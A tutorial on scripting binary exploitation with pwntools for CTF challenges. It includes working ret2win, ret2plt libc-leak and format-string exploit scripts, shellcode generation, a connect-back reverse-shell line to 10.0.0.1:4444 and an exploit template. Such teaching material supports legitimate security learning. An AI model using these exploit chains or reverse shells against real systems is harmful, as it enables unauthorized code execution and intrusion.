## Scripting Binary Interactions with pwntools

### The Underlying Concept: Process Communication and File Descriptors

When you launch a process on Linux, the kernel assigns it three standard file descriptors:

| FD | Name | Direction |
|---|---|---|
| 0 | `stdin` | input to process |
| 1 | `stdout` | output from process |
| 2 | `stderr` | error output from process |

A **pipe** is a kernel-managed unidirectional byte buffer connecting two file descriptors. When pwntools launches a binary with `process()`, it creates two pipes:

```mermaid
graph LR
    subgraph pwntools_script["Your Script"]
        A[io.send]
        B[io.recv]
    end
    subgraph kernel["Kernel"]
        P1[pipe: script→binary]
        P2[pipe: binary→script]
    end
    subgraph target["Target Binary"]
        S[stdin fd=0]
        T[stdout fd=1]
    end

    A -->|write end| P1 -->|read end| S
    T -->|write end| P2 -->|read end| B
```

`pwntools` abstracts this pipe pair into a **tube** — a uniform interface that works identically whether the underlying transport is a local pipe, a TCP socket, an SSH channel, or a serial line. This is the key architectural insight: all of pwntools' `io.*` methods work the same regardless of transport.

---

### Tube Hierarchy

```mermaid
graph TD
    A[tube — base class] --> B[process — local binary via pipes]
    A --> C[remote — TCP/UDP socket]
    A --> D[ssh_channel — over SSH]
    A --> E[listen — accept incoming connection]
    B --> F[process with pty — for interactive programs]
```

All tube subclasses share the same `recv*` / `send*` interface. Swap `process()` for `remote()` to go from local testing to remote exploitation with one line change.

---

### Context Object

The global `context` object configures architecture-dependent behavior across all pwntools operations:

```python
from pwn import *

context.arch    = 'amd64'       # amd64, i386, arm, aarch64, mips, powerpc, riscv
context.os      = 'linux'       # linux, windows, freebsd
context.bits    = 64            # derived from arch if not set
context.endian  = 'little'      # derived from arch if not set
context.log_level = 'debug'     # debug, info, warning, error — info is default

# Shorthand
context(arch='amd64', os='linux', log_level='debug')

# From ELF (recommended — sets arch/bits/endian automatically)
elf = ELF('./challenge')        # also prints checksec output
context.binary = elf            # sets context from ELF metadata
```

**Key Points:**
- Setting `context.binary = elf` is the correct practice — it automatically configures arch, bits, and endian from the binary's ELF headers, eliminating manual errors.
- `context.log_level = 'debug'` prints every byte sent and received, color-coded. Use it when a script hangs — you will immediately see where communication stalls.
- `context.log_level = 'error'` suppresses all output except errors — useful in brute-force loops where per-attempt logging is noise.

---

### Launching Processes and Connections

```python
# Local binary
io = process('./challenge')

# Local binary with arguments
io = process(['./challenge', '--level', '2'])

# Local binary with environment variable
io = process('./challenge', env={'LD_PRELOAD': './libc.so.6'})

# Remote TCP connection
io = remote('challenge.ctf.example', 1337)

# Remote UDP
io = remote('challenge.ctf.example', 1337, typ='udp')

# Remote with SSL
io = remote('challenge.ctf.example', 443, ssl=True, ssl_verify=False)

# SSH tunnel then launch binary
s = ssh('user', 'challenge.ctf.example', password='pass', port=22)
io = s.process('./challenge')

# Listen for incoming connection (for reverse shells)
io = listen(4444)
io.wait_for_connection()

# PTY — for programs that check if stdin is a terminal (vim, su, passwd)
io = process('./challenge', stdin=PTY, stdout=PTY)
```

---

### Receiving Data

```python
# Receive up to n bytes (returns immediately with whatever is available)
data = io.recv(1024)

# Receive exactly n bytes (blocks until n bytes received)
data = io.recvn(8)

# Receive one line (up to and including \n)
line = io.recvline()
line = io.recvline(keepends=False)   # strip the trailing \n

# Receive all lines until EOF
lines = io.recvlines(5)              # exactly 5 lines as a list

# Receive until delimiter appears in buffer (delimiter included in return)
data = io.recvuntil(b'> ')
data = io.recvuntil(b'> ', drop=True)  # strip the delimiter from result

# Receive until regex matches
data = io.recvregex(rb'[0-9]+\n')

# Receive all data until EOF (blocks until process/connection closes)
data = io.recvall()

# Receive whatever is in the buffer right now, non-blocking (returns b'' if empty)
data = io.recv(timeout=0)

# Clean/flush the receive buffer without returning data
io.clean()
io.clean(timeout=0.5)    # wait 0.5s for data then discard
```

**Key Points:**
- `recvuntil(b'> ')` is the most commonly used receive call — it waits for a prompt and returns everything up to and including that prompt.
- `drop=True` is useful when you only want the content before the delimiter, not the delimiter itself.
- `recv(timeout=0)` is a non-blocking poll — returns immediately with whatever bytes are available. Useful for draining output without blocking.
- All `recv*` calls accept a `timeout` keyword argument. A `pwnlib.exception.PwnlibException` (or `EOFError`) is raised on timeout or connection close.

---

### Sending Data

```python
# Send raw bytes
io.send(b'hello')

# Send bytes followed by newline
io.sendline(b'hello')              # sends b'hello\n'

# Send after receiving delimiter — combines recvuntil + send
io.sendafter(b'Enter value: ', b'42')

# Send after delimiter, append newline — most common pattern
io.sendlineafter(b'> ', b'payload')

# Send raw bytes including null bytes and non-printable data
io.send(b'\x00\x41\x42\xff')

# Send a flat list of values (packs integers per context)
io.send(flat(0xdeadbeef, b'AAAA', 0x0))
```

**Key Points:**
- `sendlineafter(b'> ', payload)` is the most common single-call pattern for prompt-response interaction. It blocks until the prompt appears, then sends payload + newline.
- Always pass `bytes`, not `str`. Use `payload.encode()` or `b'literal'`.
- `send()` does not append a newline. Many programs read lines — if your payload is ignored, you likely need `sendline()`.

---

### Packing and Unpacking Integers

Encoding integers as bytes at the correct width and endianness is fundamental to binary exploitation:

```python
# Pack integers to bytes
p8(0x41)                    # b'A'              — 1 byte
p16(0x4142)                 # b'AB'             — 2 bytes, little-endian
p32(0xdeadbeef)             # b'\xef\xbe\xad\xde' — 4 bytes, little-endian
p64(0xdeadbeefcafebabe)     # 8 bytes, little-endian

# Big-endian packing
p32(0xdeadbeef, endian='big')   # b'\xde\xad\xbe\xef'

# Unpack bytes to integers
u8(b'\x41')                 # 65
u16(b'\x41\x42')            # 0x4241
u32(b'\xef\xbe\xad\xde')   # 0xdeadbeef
u64(b'\xbe\xba\xfe\xca\xef\xbe\xad\xde')  # 0xdeadbeefcafebabe

# Signed unpacking
u32(b'\xff\xff\xff\xff', signed=True)  # -1

# Using struct directly (equivalent)
import struct
struct.pack('<I', 0xdeadbeef)   # same as p32(0xdeadbeef)
struct.unpack('<I', data)[0]    # same as u32(data)
```

**Key Points:**
- `p32`/`p64` default to little-endian, matching `context.endian`. Explicitly pass `endian='big'` for network byte order or big-endian architectures.
- Packing is fundamental to building exploit payloads: return addresses, format string offsets, and GOT/PLT addresses all require precise byte-level encoding.

---

### `flat()` — Building Payloads

`flat()` assembles multiple values into a single byte string, packing integers according to context:

```python
context.arch = 'amd64'

payload = flat(
    b'A' * 40,              # padding — kept as-is
    0xdeadbeef,             # packed as p64(0xdeadbeef) because context.bits=64
    b'/bin/sh\x00',         # bytes — kept as-is
    0x0,                    # p64(0)
)

# Equivalent manual construction
payload = b'A' * 40 + p64(0xdeadbeef) + b'/bin/sh\x00' + p64(0)

# flat with explicit word size
payload = flat(0x41424344, word_size=32)   # p32 regardless of context
```

---

### `cyclic()` — Finding Buffer Offsets

`cyclic()` generates a De Bruijn sequence — a string where every subsequence of length `n` appears exactly once. This lets you determine the exact offset to a register (e.g., RIP, EIP) after a crash:

```python
# Generate 200-byte cyclic pattern
payload = cyclic(200)
# b'aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaama...'

io = process('./vuln')
io.sendline(payload)
io.wait()                   # wait for crash

# In GDB: examine the value in RIP/EIP/RSP after crash
# e.g., RIP = 0x6161616c ('laaa' in little-endian)

# Find the offset
offset = cyclic_find(0x6161616c)    # pass the integer value from register
# or
offset = cyclic_find(b'laaa')       # pass the 4-byte sequence directly
print(offset)                        # e.g., 44
```

**Key Points:**
- Default subsequence length is 4 bytes (`n=4`), suitable for 32-bit. For 64-bit where only 6 bytes of RIP are user-controllable: `cyclic(200, n=8)` and `cyclic_find(val, n=8)`.
- After finding the offset, verify: `payload = b'A' * offset + p64(target_address)`.

---

### ELF Object — Binary Introspection

```python
elf = ELF('./challenge')

# Addresses of symbols (functions, global variables)
elf.symbols['main']             # address of main()
elf.symbols['win']              # address of win() — common CTF target
elf.sym['puts']                 # shorthand for symbols[]

# PLT and GOT entries (for ret2plt, GOT overwrite)
elf.plt['puts']                 # PLT stub address for puts
elf.got['puts']                 # GOT entry address for puts

# Base address (0 for non-PIE, load address for PIE after rebasing)
elf.address                     # 0x0 before rebasing
elf.address = 0x555555554000    # rebase to actual load address (from leak)

# After rebasing, all sym/plt/got values update automatically
elf.sym['win']                  # now returns 0x555555554000 + original_offset

# Searching for byte patterns in binary
elf.search(b'/bin/sh')          # generator of addresses containing the string
next(elf.search(b'/bin/sh\x00'))

# ROP gadget search (basic)
elf.search(asm('pop rdi; ret'))

# BSS segment (writable, often used as scratch space)
elf.bss()                       # address of BSS section
elf.bss(offset=0x100)           # BSS + offset

# Sections and segments
elf.sections                    # list of ELFSection objects
elf.get_section_by_name('.data').header.sh_addr
```

---

### GDB Integration

pwntools can attach GDB to a running process for debugging:

```python
io = process('./challenge')

# Attach GDB immediately
gdb.attach(io)

# Attach with GDB commands pre-loaded
gdb.attach(io, gdbscript='''
    break *main+42
    continue
''')

# Launch directly under GDB (paused at entry)
io = gdb.debug('./challenge', gdbscript='''
    set follow-fork-mode child
    break main
    continue
''')

# pwndbg / peda / gef — whichever is installed will load automatically
# Use context.terminal to control which terminal GDB opens in
context.terminal = ['tmux', 'splitw', '-h']   # open in tmux split
context.terminal = ['xterm', '-e']
```

**Key Points:**
- `gdb.attach(io)` is for debugging a running exploit mid-execution. Pause your script with `input("press enter to continue")` after the attach call, set breakpoints in GDB, then resume.
- `gdb.debug()` starts fresh under GDB — better for understanding control flow from the start.
- `context.terminal` must be set for `gdb.attach()` to open a new window. Without it, GDB output goes nowhere visible.

---

### Shellcode: `asm()` and `shellcraft`

```python
# Assemble instructions to bytes
code = asm('nop')                   # b'\x90'
code = asm('mov rax, 59')           # assemble for context.arch
code = asm('''
    xor rdi, rdi
    push rdi
    mov rsi, rsp
    xor rdx, rdx
    mov rax, 59
    syscall
''')

# Disassemble bytes
print(disasm(b'\x48\x31\xff'))      # xor rdi, rdi

# shellcraft: pre-written shellcode snippets
sc = shellcraft.sh()                # execve('/bin/sh', NULL, NULL) for context.arch
sc = shellcraft.amd64.linux.sh()    # explicit arch/os

# Get bytes
payload = asm(shellcraft.sh())

# Connect back shellcode
sc = shellcraft.connect('10.0.0.1', 4444) + shellcraft.dupsh()

# Useful shellcraft pieces
shellcraft.nop()                    # single NOP instruction
shellcraft.amd64.linux.syscall('SYS_read', 0, 'rsp', 256)
```

**Key Points:**
- `asm()` uses the assembler backend specified by `context.arch`. Always set `context.arch` before calling `asm()`.
- `shellcraft` generates architecture-aware shellcode. Use the explicit `shellcraft.amd64.linux.*` namespace to avoid ambiguity when context is not set.

---

### ROP Chain Construction with `ROP`

```python
elf = ELF('./challenge')
rop = ROP(elf)

# Add gadgets
rop.raw(0xdeadbeef)                 # raw value (address or data)
rop.call('puts', [elf.got['puts']]) # call puts(puts@got) — for leaking libc
rop.call('main')                    # return to main after leak

# pop rdi; ret gadget — set first argument
rop.rdi = elf.got['puts']           # shorthand for finding and using pop rdi; ret

# Print the chain for debugging
print(rop.dump())

# Get raw bytes
chain = rop.chain()

# Multiple libraries for ROP (e.g., after libc leak)
libc = ELF('./libc.so.6')
libc.address = leaked_base          # rebase after leak
rop2 = ROP([elf, libc])
rop2.call('system', [next(libc.search(b'/bin/sh\x00'))])
```

---

### Worked Example: ret2win

**Challenge:** Buffer overflow, no PIE, no stack canary. A `win()` function exists that prints the flag.

```python
from pwn import *

elf = ELF('./ret2win')
context.binary = elf
context.log_level = 'info'

# Local or remote — swap this one line
io = process('./ret2win')
# io = remote('challenge.ctf.example', 1337)

# Step 1: Find offset using cyclic pattern
# (done offline: run with cyclic(200), crash, find RIP value in GDB)
OFFSET = 40   # found via cyclic_find()

# Step 2: Build payload
# [padding] [return address = win()]
win_addr = elf.sym['win']
log.info(f"win() @ {hex(win_addr)}")

payload = flat(
    b'A' * OFFSET,
    win_addr,        # packed as p64 because context.bits = 64
)

# Step 3: Send payload
io.sendlineafter(b'> ', payload)

# Step 4: Receive flag
io.interactive()
# or
flag = io.recvall(timeout=3)
print(flag)
```

---

### Worked Example: ret2plt — Libc Leak and Shell

**Challenge:** Buffer overflow with partial RELRO. Leak `puts` address from GOT via PLT to defeat ASLR, calculate libc base, then call `system("/bin/sh")`.

```python
from pwn import *

elf = ELF('./challenge')
libc = ELF('./libc.so.6')   # provided with challenge, or use pwntools' LibcSearcher
context.binary = elf

io = process('./challenge')

# ── Stage 1: Leak puts address from GOT ─────────────────────────
rop = ROP(elf)

# x86-64 calling convention: first arg in RDI
# puts(puts@got) — leaks the runtime address of puts
rop.call(elf.plt['puts'], [elf.got['puts']])
rop.call(elf.sym['main'])   # return to main for second stage

OFFSET = 40
payload1 = b'A' * OFFSET + rop.chain()

io.sendlineafter(b'> ', payload1)

# Read the leaked 8-byte address (little-endian)
leaked = u64(io.recvn(6).ljust(8, b'\x00'))
log.success(f"Leaked puts @ {hex(leaked)}")

# ── Calculate libc base ──────────────────────────────────────────
libc.address = leaked - libc.sym['puts']
log.success(f"libc base @ {hex(libc.address)}")

# ── Stage 2: Call system("/bin/sh") ─────────────────────────────
rop2 = ROP([elf, libc])

# Stack alignment: on x86-64, system() requires 16-byte aligned stack
# A bare 'ret' gadget adds 8 bytes, fixing misalignment
rop2.raw(rop2.find_gadget(['ret']).address)    # alignment gadget
rop2.call(libc.sym['system'], [next(libc.search(b'/bin/sh\x00'))])

payload2 = b'A' * OFFSET + rop2.chain()
io.sendlineafter(b'> ', payload2)

io.interactive()   # drop to shell
```

**Key Points:**
- `io.recvn(6).ljust(8, b'\x00')` — `puts` prints up to a null byte. A 6-byte read padded with null bytes handles the common case where the high two bytes of a 64-bit address are `\x00\x00`.
- `libc.address = leaked - libc.sym['puts']` rebases the entire ELF object. All subsequent `libc.sym[]` lookups reflect the runtime address automatically.
- The `ret` alignment gadget is specific to x86-64 ABI — `system()` in glibc uses SSE instructions that fault on unaligned stack. [Inference] Whether alignment is needed depends on the specific libc version and compiler; it is a common source of unexplained segfaults after a seemingly correct ROP chain.

---

### Worked Example: Format String Leak

**Challenge:** `printf(user_input)` — format string vulnerability. Leak stack values to find a canary or return address.

```python
from pwn import *

context.arch = 'amd64'
io = process('./fmt_vuln')

def leak(offset):
    """Leak 8 bytes from stack at printf argument offset."""
    io_tmp = process('./fmt_vuln')
    io_tmp.sendlineafter(b'> ', f'%{offset}$p'.encode())
    # %N$p: print the Nth printf argument as a pointer (hex)
    line = io_tmp.recvline().strip()
    io_tmp.close()
    try:
        return int(line, 16)
    except ValueError:
        return None

# Scan stack offsets for recognizable values
for i in range(1, 30):
    val = leak(i)
    if val:
        print(f"offset {i:2d}: {hex(val)}")

# If stack canary is at offset 15 (ends in 00):
# canary = leak(15)
# Return address typically follows canary
```

---

### `interactive()` — Dropping to a Shell

```python
io.interactive()
```

After sending an exploit that spawns a shell (via shellcode or ROP), `interactive()` connects your terminal's stdin/stdout directly to the tube. You can type shell commands and see their output. Press `Ctrl-C` then `Ctrl-D` to exit.

`interactive()` also works to manually inspect a server's behavior mid-script — you can insert it between automated steps to interact manually.

---

### Utility Functions Reference

```python
# Encoding
enhex(b'\xde\xad')          # 'dead'
unhex('dead')               # b'\xde\xad'
b64e(b'data')               # base64 encode
b64d('ZGF0YQ==')            # base64 decode
bits(b'A')                  # [0,1,0,0,0,0,0,1] — bit array
unbits([0,1,0,0,0,0,0,1])  # b'A'
xor(b'hello', b'key')       # cyclic XOR
xor(b'hello', 0x41)         # XOR all bytes with single value

# Printing and logging
log.info('message')         # [*] message
log.success('got flag')     # [+] got flag
log.warning('odd behavior') # [!] odd behavior
log.debug('raw: %s', data)  # [DEBUG] raw: ...
print(hexdump(data))        # formatted hex+ASCII dump

# Misc
pause()                     # wait for Enter keypress (for attaching GDB)
sleep(1)                    # time.sleep(1)
args.REMOTE                 # True if 'REMOTE' passed on command line
args.GDB                    # True if 'GDB' passed
```

#### Conditional Local/Remote with `args`

```python
if args.REMOTE:
    io = remote('challenge.ctf.example', 1337)
else:
    io = process('./challenge')

if args.GDB:
    gdb.attach(io, gdbscript='break main\ncontinue\n')
```

Run as:
```bash
python3 solve.py           # local
python3 solve.py REMOTE    # remote
python3 solve.py GDB       # local with GDB attached
```

---

### Complete Exploit Script Template

```python
#!/usr/bin/env python3
from pwn import *

# ── Binary and context ───────────────────────────────────────────
elf  = ELF('./challenge', checksec=False)
libc = ELF('./libc.so.6', checksec=False)  # remove if not needed
context.binary   = elf
context.log_level = 'info'

# ── Connection ───────────────────────────────────────────────────
def conn():
    if args.REMOTE:
        return remote('challenge.ctf.example', 1337)
    if args.GDB:
        return gdb.debug('./challenge', gdbscript='''
            break main
            continue
        ''')
    return process('./challenge')

io = conn()

# ── Offset (found via cyclic + GDB) ─────────────────────────────
OFFSET = 40

# ── Stage 1 ─────────────────────────────────────────────────────

# ── Stage 2 ─────────────────────────────────────────────────────

# ── Flag ─────────────────────────────────────────────────────────
io.interactive()
```

---

**Related Topics**

- Stack-based buffer overflow — controlling RIP/EIP, ret2win, ret2shellcode
- Return-Oriented Programming — building chains with `ROP()`, gadget finding, libc leaks
- Format string exploitation — arbitrary read/write with `%n`, leaking canaries
- GOT/PLT overwrite — redirecting library function calls via Global Offset Table
- Heap exploitation scripting — interacting with malloc/free challenges in pwntools
- PIE bypass — leaking code addresses to defeat position-independent executables
- Stack canary bypass — leaking canary via format string or partial overwrite
- `pwndbg` / `gef` workflow — integrating with pwntools GDB session for heap and ROP analysis
- shellcraft deep dive — custom shellcode for constrained environments (no null bytes, alphanumeric)
- LibcSearcher and libc.rip — identifying libc version from leaked addresses